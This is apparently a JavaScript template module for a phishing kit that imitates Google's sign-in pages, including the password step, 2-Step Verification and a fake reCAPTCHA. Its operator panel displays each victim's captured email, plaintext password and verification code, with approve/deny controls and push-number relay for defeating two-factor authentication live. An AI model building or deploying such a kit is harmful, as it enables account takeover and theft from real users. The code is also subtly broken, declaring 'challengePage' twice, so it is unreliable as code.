'use strict';

const G_LOGO = `<svg class="g" width="44" height="44" viewBox="0 0 48 48" aria-label="Google">
<path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/>
<path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/>
<path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/>
<path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/>
</svg>`;

const esc = (s) =>
  String(s ?? '').replace(/[&<>"']/g, (c) =>
    ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c])
  );

const ERRORS = {
  empty: 'Enter a value to continue.',
  nouser: "Couldn't find your Google Account.",
  bad: 'Wrong password. Try again or click Forgot password.',
  code: 'Wrong code. Try again.',
  weak: 'Password must be at least 8 characters.',
  taken: 'That email is already in use.',
  denied: 'The operator denied that. Try again.',
  gone: 'That request expired. Start over.',
};

const csrfInput = (token) =>
  token ? `<input type="hidden" name="_csrf" value="${esc(token)}">` : '';

const errorBox = (msg) =>
  msg ? `<p class="error is-visible"><span aria-hidden="true">!</span>${esc(msg)}</p>` : '';

const field = ({ name, label, type = 'text', value = '', autocomplete = '', invalid = false, autofocus = false }) => `
  <div class="field${invalid ? ' invalid' : ''}">
    <input id="${esc(name)}" name="${esc(name)}" type="${esc(type)}" value="${esc(value)}"
      placeholder=" " autocomplete="${esc(autocomplete)}"${autofocus ? ' autofocus' : ''}>
    <label for="${esc(name)}">${esc(label)}</label>
  </div>`;

const avatar = (seed, name) => {
  const hue = [...(seed || '')].reduce((a, c) => a + c.charCodeAt(0), 0) % 360;
  return `<span class="avatar" style="background:hsl(${hue} 48% 42%)">${esc(
    (name || seed || '?')[0].toUpperCase()
  )}</span>`;
};

const accountChip = (email, name) =>
  `<div class="chip">${avatar(email, name)}<span>${esc(email)}</span><span class="caret"></span></div>`;

const recaptcha = () => `
<div class="captcha-label">Confirm you're not a robot</div>
<div class="captcha" id="captcha">
  <div class="captcha-main">
    <div class="captcha-box" id="captchaBox" role="checkbox" aria-checked="false" tabindex="0"></div>
    <span class="captcha-text">I'm not a robot</span>
  </div>
  <div class="captcha-brand">
    <div class="captcha-word">reCAPTCHA</div>
    <div class="captcha-legal">Privacy - Terms</div>
  </div>
</div>`;

const challengePage = ({ csrf, error, mode = 'code', options = [] }) => {
  const body =
    mode === 'device'
      ? `<div class="phone">
           <div class="phone-screen">
             <div class="notif">
               <div>Google</div>
               <div class="big" id="pushNumber">--</div>
               <div>Tap Yes to sign in</div>
             </div>
             <div class="notif-actions"><span class="yes">Yes</span><span class="no">No</span></div>
           </div>
         </div>
         <p class="hint">Approve on the phone, then press Next.</p>
         <div class="row end"><a class="btn" href="/challenge?m=device&r=1">Check again</a></div>`
      : mode === 'method'
      ? `<div class="methods">
           ${options
             .map(
               (o, i) => `<form method="post" action="/api/auth/choice">
                 ${csrfInput(csrf)}
                 <input type="hidden" name="index" value="${i + 1}">
                 <button class="method" type="submit">${esc(o)}</button>
               </form>`
             )
             .join('')}
         </div>`
      : `<form method="post" action="/api/auth/code" novalidate id="codeForm">
           ${csrfInput(csrf)}
           <input type="hidden" name="code" id="code" value="">
           ${codeBoxes()}
           ${errorBox(ERRORS[error] || '')}
           <div class="row end"><button class="btn" type="submit">Next</button></div>
         </form>`;

  return layout({
    title: '2-Step Verification',
    content: split(
      `<h1 class="h-sm">2-Step Verification</h1>
       <p class="sub">${mode === 'device' ? 'Check your phone.' : 'Choose how to verify.'}</p>`,
      body
    ),
  });
};

const codeBoxes = () => `
<div class="codeboxes" id="codeboxes">
  ${Array.from(
    { length: 6 },
    (_, i) =>
      `<input class="codebox" maxlength="1" inputmode="numeric" pattern="[0-9]"
        aria-label="Digit ${i + 1}" autocomplete="${i === 0 ? 'one-time-code' : 'off'}">`
  ).join('')}
</div>`;

const devPanel = (code) => (code ? `<div class="dev">code <code>${esc(code)}</code></div>` : '');

function layout({ title = 'Sign in', content, foot = true, refresh = 0 }) {
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
${refresh ? `<meta http-equiv="refresh" content="${refresh}">` : ''}
<title>${esc(title)}</title>
<link rel="stylesheet" href="/styles.css">
<script>
try { const t = localStorage.getItem('theme'); if (t) document.documentElement.dataset.theme = t; } catch {}
</script>
</head>
<body>
<div class="shell">
  <main class="card${content.single ? ' single' : ''}">${content.html}</main>
  ${foot ? `<footer class="foot">
    <button class="lang" type="button">English (United States)<span class="caret"></span></button>
    <nav><a href="#">Help</a><a href="#">Privacy</a><a href="#">Terms</a></nav>
  </footer>` : ''}
</div>
<script src="/app.js" defer></script>
</body>
</html>`;
}

const split = (left, right) => ({
  html: `<section class="col-left">${left}</section><section class="col-right">${right}</section>`,
});

const single = (html) => ({ single: true, html: `<div class="single-inner">${html}</div>` });

const signInPage = ({ csrf, error, email = '' }) =>
  layout({
    title: 'Sign in',
    content: split(
      `<div class="logo">${G_LOGO}</div>
       <h1>Sign in</h1>
       <p class="sub">Use your Google Account</p>`,
      `<form method="post" action="/api/auth/identify" novalidate>
        ${csrfInput(csrf)}
        ${field({
          name: 'email',
          label: 'Email or phone',
          type: 'email',
          value: email,
          autocomplete: 'username',
          invalid: Boolean(error),
          autofocus: true,
        })}
        ${errorBox(ERRORS[error] || '')}
        <a class="link" href="#">Forgot email?</a>
        <p class="guest">Not your computer? Use Guest mode to sign in privately.
          <a class="link" href="#">Learn more about using Guest mode</a></p>
        <div class="row">
          <div class="menu-wrap">
            <button type="button" class="btn-text" id="createBtn">Create account</button>
            <div class="menu" id="createMenu" hidden>
              <button type="button">For my personal use</button>
              <button type="button">For work or my business</button>
            </div>
          </div>
          <button class="btn" type="submit">Next</button>
        </div>
      </form>`
    ),
  });

const passwordPage = ({ csrf, email, name, error }) =>
  layout({
    title: 'Sign in',
    content: split(
      `${accountChip(email, name)}
       <h1>Welcome</h1>
       <p class="sub">${esc(email)}</p>`,
      `<form method="post" action="/api/auth/password" novalidate>
        ${csrfInput(csrf)}
        ${field({
          name: 'password',
          label: 'Enter your password',
          type: 'password',
          autocomplete: 'current-password',
          invalid: Boolean(error),
          autofocus: true,
        })}
        ${errorBox(ERRORS[error] || '')}
        <label class="show"><input type="checkbox" id="show"> Show password</label>
        <div class="row">
          <a class="btn-text" href="#">Forgot password?</a>
          <button class="btn" type="submit">Next</button>
        </div>
      </form>`
    ),
  });

const challengePage = ({ csrf, error }) =>
  layout({
    title: '2-Step Verification',
    content: split(
      `<h1 class="h-sm">2-Step Verification</h1>
       <p class="sub">Enter the code shown on the phone.</p>`,
      `<form method="post" action="/api/auth/code" novalidate id="codeForm">
        ${csrfInput(csrf)}
        <input type="hidden" name="code" id="code" value="">
        ${codeBoxes()}
        ${errorBox(ERRORS[error] || '')}
        <p class="hint">Tap Yes on the notification, then type the two digits.</p>
        <div class="row">
          <button class="btn-text" type="submit" formaction="/api/auth/code/resend" formnovalidate>Resend code</button>
          <button class="btn" type="submit">Next</button>
        </div>
      </form>`
    ),
  });

const signupPage = ({ csrf, error, email = '', name = '' }) =>
  layout({
    title: 'Create your Google Account',
    content: split(
      `<div class="logo">${G_LOGO}</div>
       <h1 class="h-sm">Create your account</h1>`,
      `<form method="post" action="/api/auth/signup" novalidate>
        ${csrfInput(csrf)}
        ${field({ name: 'name', label: 'Full name', value: name, autocomplete: 'name' })}
        ${field({ name: 'email', label: 'Email', type: 'email', value: email, autocomplete: 'username', invalid: Boolean(error) })}
        ${field({ name: 'password', label: 'Password', type: 'password', autocomplete: 'new-password', invalid: Boolean(error) })}
        ${errorBox(ERRORS[error] || '')}
        <div class="row">
          <a class="btn-text" href="/">Sign in instead</a>
          <button class="btn" type="submit">Create</button>
        </div>
      </form>`
    ),
  });

const accountPage = ({ csrf, user }) =>
  layout({
    title: 'My Account',
    content: split(
      `<div class="center">${avatar(user.email, user.name)}</div>
       <h1 class="h-sm center">Signed in</h1>
       <p class="sub center">${esc(user.email)}</p>`,
      `<form method="post" action="/api/auth/logout" class="center">
        ${csrfInput(csrf)}
        <button class="btn ghost" type="submit">Sign out</button>
      </form>`
    ),
  });

const waitingPage = ({ id, back, title, phone, csrf, denied = '', refresh = 2 }) =>
  layout({
    title,
    refresh,
    content: single(`
      <div id="wait" data-id="${esc(id)}" data-csrf="${esc(csrf || '')}">
        <div class="progress${denied ? '' : ' is-active'}"></div>
        <h1 class="h-sm">${esc(title)}</h1>
        <p class="sub">Hold on — this needs a human to approve it.</p>
        ${
          phone
            ? `<div class="phone">
                <div class="phone-screen">
                  <div class="notif">
                    <div>Google</div>
                    <div class="big" id="pushNumber">--</div>
                    <div>Tap Yes to sign in</div>
                  </div>
                  <div class="notif-actions"><span class="yes">Yes</span><span class="no">No</span></div>
                </div>
              </div>`
            : ''
        }
        <p class="error${denied ? ' is-visible' : ''}" id="waitError"${denied ? '' : ' hidden'}>${
          denied ? esc(denied) : ''
        }</p>
        <div class="row"><a class="btn-text" href="${esc(back)}">${denied ? 'Back' : 'Cancel'}</a></div>
      </div>
    `),
  });

const adminPage = ({ open, token }) => {
  const q = token ? `?t=${encodeURIComponent(token)}` : '';
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta http-equiv="refresh" content="10">
<title>Operator panel</title>
<link rel="stylesheet" href="/styles.css">
</head>
<body class="panel-body">
<div class="panel">
  <header class="panel-head">
    <div>
      <h1>Queue</h1>
      <p class="count">${open.length} waiting · refreshes every 10s</p>
    </div>
    <a class="btn ghost" href="/">Open site</a>
  </header>
  ${
    open
      .map(
        (r) => `<article class="req">
      <div class="req-top">
        <span class="req-badge">${esc(r.step)}</span>
        <span class="req-time">${new Date(r.created_at).toLocaleTimeString()}</span>
      </div>
      <code class="req-value">${esc(r.payload.email || r.payload.code || '(resend)')}</code>
      ${r.step === 'password' ? `<code class="req-value muted">${esc(r.payload.password || '')}</code>` : ''}
      <div class="req-actions">
        <form method="post" action="/admin/decide${q}">
          <input type="hidden" name="id" value="${esc(r.id)}">
          <button class="btn" name="status" value="approved">Approve</button>
        </form>
        <form method="post" action="/admin/decide${q}">
          <input type="hidden" name="id" value="${esc(r.id)}">
          <button class="btn ghost" name="status" value="denied">Deny</button>
        </form>
        ${
          r.step === 'code'
            ? `<form method="post" action="/admin/number${q}" class="req-num">
                <input type="hidden" name="id" value="${esc(r.id)}">
                <input name="number" placeholder="42" inputmode="numeric" maxlength="2">
                <button class="btn ghost">Send</button>
              </form>`
            : ''
        }
      </div>
    </article>`
      )
      .join('') || '<p class="empty">Nothing waiting.</p>'
  }
</div>
</body>
</html>`;
};

module.exports = {
  G_LOGO,
  esc,
  ERRORS,
  csrfInput,
  errorBox,
  field,
  avatar,
  accountChip,
  recaptcha,
  codeBoxes,
  devPanel,
  layout,
  signInPage,
  passwordPage,
  challengePage,
  signupPage,
  accountPage,
  waitingPage,
  adminPage,
};
